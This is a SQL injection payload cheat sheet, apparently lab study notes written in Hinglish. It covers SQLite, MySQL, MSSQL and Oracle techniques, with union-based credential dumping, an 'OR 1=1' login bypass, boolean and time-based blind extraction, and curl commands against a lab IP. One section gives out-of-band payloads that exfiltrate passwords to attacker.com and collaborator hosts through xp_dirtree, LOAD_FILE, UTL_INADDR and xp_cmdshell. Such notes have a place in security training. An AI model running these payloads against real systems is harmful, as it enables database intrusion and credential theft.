# SQL Injection — Payloads & Techniques

## 1. SQLite Injection

```sql
'Union Select sqlite_version()'
```
Use case: Confirm karo DB SQLite hai aur injection point kaam kar raha hai.

```sql
' Union Select Group_Concat(name) FROM sqlite_master Where type='table' AND '1'='1
```
Use case: Database ke saare table names ek saath nikalo.

```sql
' Union Select sql FROM sqlite_master Where type='table' AND name='admintable
```
Use case: Specific table ka schema (structure) dekho.

```sql
'Union Select group_concat(username) FROM admintable '
'Union Select password from admintable Where username='TryHackMeAdmin
'Union Select password from admintable Where username='flag
```
Use case: Specific column/row ka data extract karna (usernames, passwords, flags).

### 1.1 SQLite Blind SQLi (`ORDER BY` + `CASE WHEN`)

#### Step 1: DBMS identify karna
```sql
SELECT sqlite_version();
SELECT version();
```
> `version()` SQLite ka function nahi hai — isko test karke DBMS identify kiya ja sakta hai.

#### Step 2: Database tables enumerate karna
```sql
-- Total tables count
SELECT COUNT(*) FROM sqlite_master WHERE type='table';

-- Saare table names
SELECT name FROM sqlite_master WHERE type='table';

-- Row by row enumeration
SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 0;
SELECT name FROM sqlite_master WHERE type='table' LIMIT 1 OFFSET 1;
```

#### Step 3: Table ka structure / schema dekhna
```sql
-- CREATE statement
SELECT sql FROM sqlite_master WHERE type='table' AND name='flag';

-- Columns list
PRAGMA table_info('flag');
SELECT name FROM pragma_table_info('flag');

-- Check whether a specific column exists
SELECT COUNT(*) FROM pragma_table_info('flag') WHERE name='flag';
```

#### Step 4: Data read & length find karna
```sql
SELECT * FROM flag;
SELECT flag FROM flag LIMIT 1;

-- Length find / boolean check (1 = true, 0 = false)
SELECT length(flag) FROM flag LIMIT 1;
SELECT length(flag) = 38 FROM flag LIMIT 1;
```

#### Step 5: Individual characters extract karna (`substr()`)
SQLite mein `substr()` use hota hai (1-based index):
```sql
SELECT substr(flag,1,1) FROM flag LIMIT 1;   -- 1st character
SELECT substr(flag,2,1) FROM flag LIMIT 1;   -- 2nd character
SELECT substr(flag,1,5) FROM flag LIMIT 1;   -- first 5 characters
SELECT substr(flag,10,1) FROM flag LIMIT 1;  -- 10th character
```

#### Step 6: Boolean-Based `CASE WHEN` (jab direct output na mile)
Basic structure (`ORDER BY` parameter ke andar sorting change karke true/false detect karo):
```sql
CASE WHEN condition THEN title ELSE done END

-- Sanity checks
CASE WHEN 1=1 THEN title ELSE done END   -- true
CASE WHEN 1=2 THEN title ELSE done END   -- false

-- Flag length check
CASE WHEN (SELECT length(flag) FROM flag LIMIT 1)=38 THEN title ELSE done END

-- Character check
CASE WHEN (SELECT substr(flag,1,1) FROM flag LIMIT 1)='f' THEN title ELSE done END
```

#### Step 7: Lab cURL commands
```bash
# Normal request
curl -i 'http://10.49.187.247/?order=done'

# ORDER BY true / false tests
curl -sG 'http://10.49.187.247/' \
  --data-urlencode 'order=CASE WHEN 1=1 THEN title ELSE done END'
curl -sG 'http://10.49.187.247/' \
  --data-urlencode 'order=CASE WHEN 1=2 THEN title ELSE done END'

# Identify SQLite
curl -sG 'http://10.49.187.247/' \
  --data-urlencode "order=CASE WHEN sqlite_version() IS NOT NULL THEN title ELSE done END"

# Flag length check
curl -sG 'http://10.49.187.247/' \
  --data-urlencode "order=CASE WHEN (SELECT length(flag) FROM flag LIMIT 1)=38 THEN title ELSE done END"

# Specific character check
curl -sG 'http://10.49.187.247/' \
  --data-urlencode "order=CASE WHEN (SELECT substr(flag,1,1) FROM flag LIMIT 1)='f' THEN title ELSE done END"
```

#### SQLite Quick Revision
| Task / Function | SQLite | Purpose |
| :--- | :--- | :--- |
| Version | `sqlite_version()` | SQLite version check |
| Tables | `sqlite_master` | Database tables / schema metadata |
| Columns | `PRAGMA table_info()` | Table columns inspect karo |
| Row count | `COUNT(*)` | Count records |
| Limit / Skip | `LIMIT` / `OFFSET` | Specific row select karo |
| String length | `length()` | String length check |
| Extract chars | `substr()` | Substring extraction |
| Conditional | `CASE WHEN` | Blind boolean branching |
| All columns | `SELECT *` | Retrieve all columns |

---

## 2. In-Band UNION & Auth Bypass (MySQL)

### 2.1 Union-Based SQLi Workflow
Jab query ka output direct page par render hota hai (e.g., `?id=1` → `SELECT * FROM article WHERE id =`):

```sql
-- 1. Column count find karo (jab tak error khatam na ho)
1 UNION SELECT 1
1 UNION SELECT 1,2
1 UNION SELECT 1,2,3

-- 2. Original row hide karke UNION output dikhao (id=0)
0 UNION SELECT 1,2,3

-- 3. Current database name
0 UNION SELECT 1,2,database()

-- 4. Tables enumerate karo
0 UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema = 'sqli_one'

-- 5. Target table ke columns
0 UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name = 'staff_users'

-- 6. Credentials dump
0 UNION SELECT 1,2,group_concat(username,':',password SEPARATOR '<br>') FROM staff_users
```
Use case: Dono `SELECT` statements mein column count match hona chahiye; `id=0` se legit row empty hoti hai to injected row visible ho jati hai. `group_concat()` multiple rows ko ek single column mein combine karta hai.

### 2.2 Authentication Bypass
Login query example:
```sql
SELECT * FROM users WHERE username='' AND password='' LIMIT 1;
```
Username field mein payload:
```sql
' OR 1=1;--
```
Resulting query:
```sql
SELECT * FROM users WHERE username='' OR 1=1;--' AND password='anything' LIMIT 1;
```
- `OR 1=1` poori `WHERE` condition ko always true kar deta hai.
- `;--` query end karke baqi `AND password=` check ko comment out kar deta hai.
- DB first row return karta hai aur app us user ke taur par login karwa deti hai.

---

## 3. Blind SQLi — Boolean-Based & Time-Based (MySQL)

### 3.1 Boolean-Based Blind SQLi
Jab data page par nahi dikhta, lekin app true/false ka binary signal deti hai (e.g., JSON `{"taken":true}` vs `{"taken":false}` ya subtle HTML change).

Backend query pattern:
```sql
SELECT * FROM users WHERE username = '%username%' LIMIT 1;
```

```sql
-- 1. Injection confirm karo ('%' always true)
admin123' UNION SELECT 1,2,3 WHERE database() LIKE '%';--

-- 2. Database name char-by-char (e.g., s% -> sq% -> ... -> sqli_three)
admin123' UNION SELECT 1,2,3 WHERE database() LIKE 'a%';--
admin123' UNION SELECT 1,2,3 WHERE database() LIKE 's%';--

-- 3. Table names
admin123' UNION SELECT 1,2,3 FROM information_schema.tables WHERE table_schema = 'sqli_three' AND table_name LIKE 'u%';--

-- 4. Column names
admin123' UNION SELECT 1,2,3 FROM information_schema.columns WHERE table_name = 'users' AND column_name LIKE 'u%';--

-- 5. Username & password extract karo (end mein wildcard hata ke exact match confirm karo)
admin123' UNION SELECT 1,2,3 FROM users WHERE username LIKE 'a%';--
admin123' UNION SELECT 1,2,3 FROM users WHERE username='admin' AND password LIKE '3%';--
```

### 3.2 Time-Based Blind SQLi
Jab response bilkul identical ho (same content, status code, headers — e.g., `Referrer` header injection) — sirf response time se true/false deduce karo.

```sql
-- 1. Column count + injection confirm (delay aaye = match!)
admin123' UNION SELECT SLEEP(5);--        -- no delay (wrong count)
admin123' UNION SELECT SLEEP(5),2;--      -- 5s delay (2 columns!)

-- 2. Database name char-by-char (no '%' at end confirms full name)
admin123' UNION SELECT SLEEP(5),2 WHERE database() LIKE 's%';--
admin123' UNION SELECT SLEEP(5),2 WHERE database() LIKE 'sqli_four';--

-- 3. Tables & columns enumerate karo
admin123' UNION SELECT SLEEP(5),2 FROM information_schema.tables WHERE table_schema = 'sqli_four' AND table_name LIKE 'u%';--

-- 4. Password extract karo
admin123' UNION SELECT SLEEP(3),2 FROM users WHERE username='admin' AND password LIKE '4%';--
```
> **Caution:** Network latency false positives de sakti hai — longer sleep (`5–10s`) use karo aur har character 2x verify karo. MSSQL equivalent: `WAITFOR DELAY '0:0:5'`.

### 3.3 When To Use Which
| Scenario | Technique |
| :--- | :--- |
| Output/errors directly visible | In-Band (Union-Based) |
| App shows different content for true vs false | Boolean-Based Blind |
| Response looks identical no matter what | Time-Based Blind |
| Time-based blocked or too noisy/unreliable | Out-of-Band (OOB) |

---

## 4. Blind SQLi — Out-of-Band Exfiltration (OOB)

OOB tab use hota hai jab In-Band, Boolean, aur Time-Based sab fail ho jayein **lekin database server outbound connections (DNS/HTTP) bana sakta ho**. Agar firewall outbound traffic block karta hai, OOB kaam nahi karega.

- **Attack channel:** normal web request jisme SQLi payload jata hai.
- **Data channel:** DB server ka outbound DNS/HTTP request tumhare listener tak, jisme data subdomain/path mein embedded hota hai.

### MySQL (Windows UNC `LOAD_FILE` trick)
```sql
SELECT LOAD_FILE(CONCAT('\\\\', (SELECT database()), '.attacker.com\\share'));
```
Use case: Windows-based MySQL par UNC path DNS lookup trigger karta hai — DB name subdomain ban kar tumhare DNS server logs mein aa jata hai.

### MSSQL (`xp_dirtree` & `xp_cmdshell` tricks)
```sql
-- DNS exfiltration (xp_dirtree)
'; declare @p varchar(1024);
set @p=(SELECT password FROM users WHERE username='Administrator');
exec('master..xp_dirtree "//'+@p+'.cwcsgt05ikji0n1f2qlzn5118sek29.burpcollaborator.net/a"')--

-- Direct lookup (simple trigger)
EXEC master..xp_dirtree '\\attacker.com\share';

-- OS command execution (agar xp_cmdshell enabled ho; modern MSSQL mein default off hota hai)
EXEC xp_cmdshell 'nslookup data.attacker.com';
```
Use case: Jab direct response na mile (blind SQLi), to data ko DNS lookup ke through apne Burp Collaborator (ya out-of-band server) tak bhej do. Password automatically subdomain bankar DNS request mein chala jata hai.

### Oracle (`UTL_INADDR` trick)
```sql
'union SELECT UTL_INADDR.get_host_address((select username || '-' || password from users where username='administrator')||'.exfsqpf832grf8zyf8u6bksdz45wtwhl.oastify.com') from dual--
```
Use case: Same concept Oracle DB ke liye — DNS resolution function ko abuse karke data exfiltrate karo.

### Receiving Callbacks (Listeners)
- **Burp Collaborator** — unique subdomain + automatic DNS/HTTP callback logging.
- **Interactsh (ProjectDiscovery)** — free, open-source, self-hostable alternative.
- **Custom listener** — Python DNS server (`dnslib`) ya bare-bones HTTP server.

### OOB Limitations
- DB server ko outbound network access chahiye (production firewalls aksar block karte hain).
- Payloads DB-engine-specific hote hain (MySQL / MSSQL / PostgreSQL / Oracle).
- DNS subdomain labels ki max length **63 characters** hoti hai.
- Direct extraction ke muqable mein slower aur flakier hota hai.

> **Concept:** In techniques mein attacker response directly nahi dekh pata, lekin apne controlled DNS/collaborator server ke logs mein incoming request (jisme data embedded hai) dekh leta hai.

---

## 5. Quick Tips
- Pehle `'` (single quote) daal ke error trigger karne ki koshish karo — agar error aaye to injection point confirm.
- `UNION SELECT` tab kaam karta hai jab columns ki tadaad match ho (`ORDER BY` ya progressive `UNION SELECT 1,2,...` se pehle count karo).
- Blind/out-of-band tab use karo jab response mein kuch na dikhe.
- Time-based SQLi mein network jitter se bachne ke liye `SLEEP(5)`–`SLEEP(10)` rakho aur exact match confirm karne ke liye end mein `%` wildcard hata kar test karo.
- Real engagements mein manual verification ke baad character-by-character blind extraction ke liye `sqlmap` se automate karo.
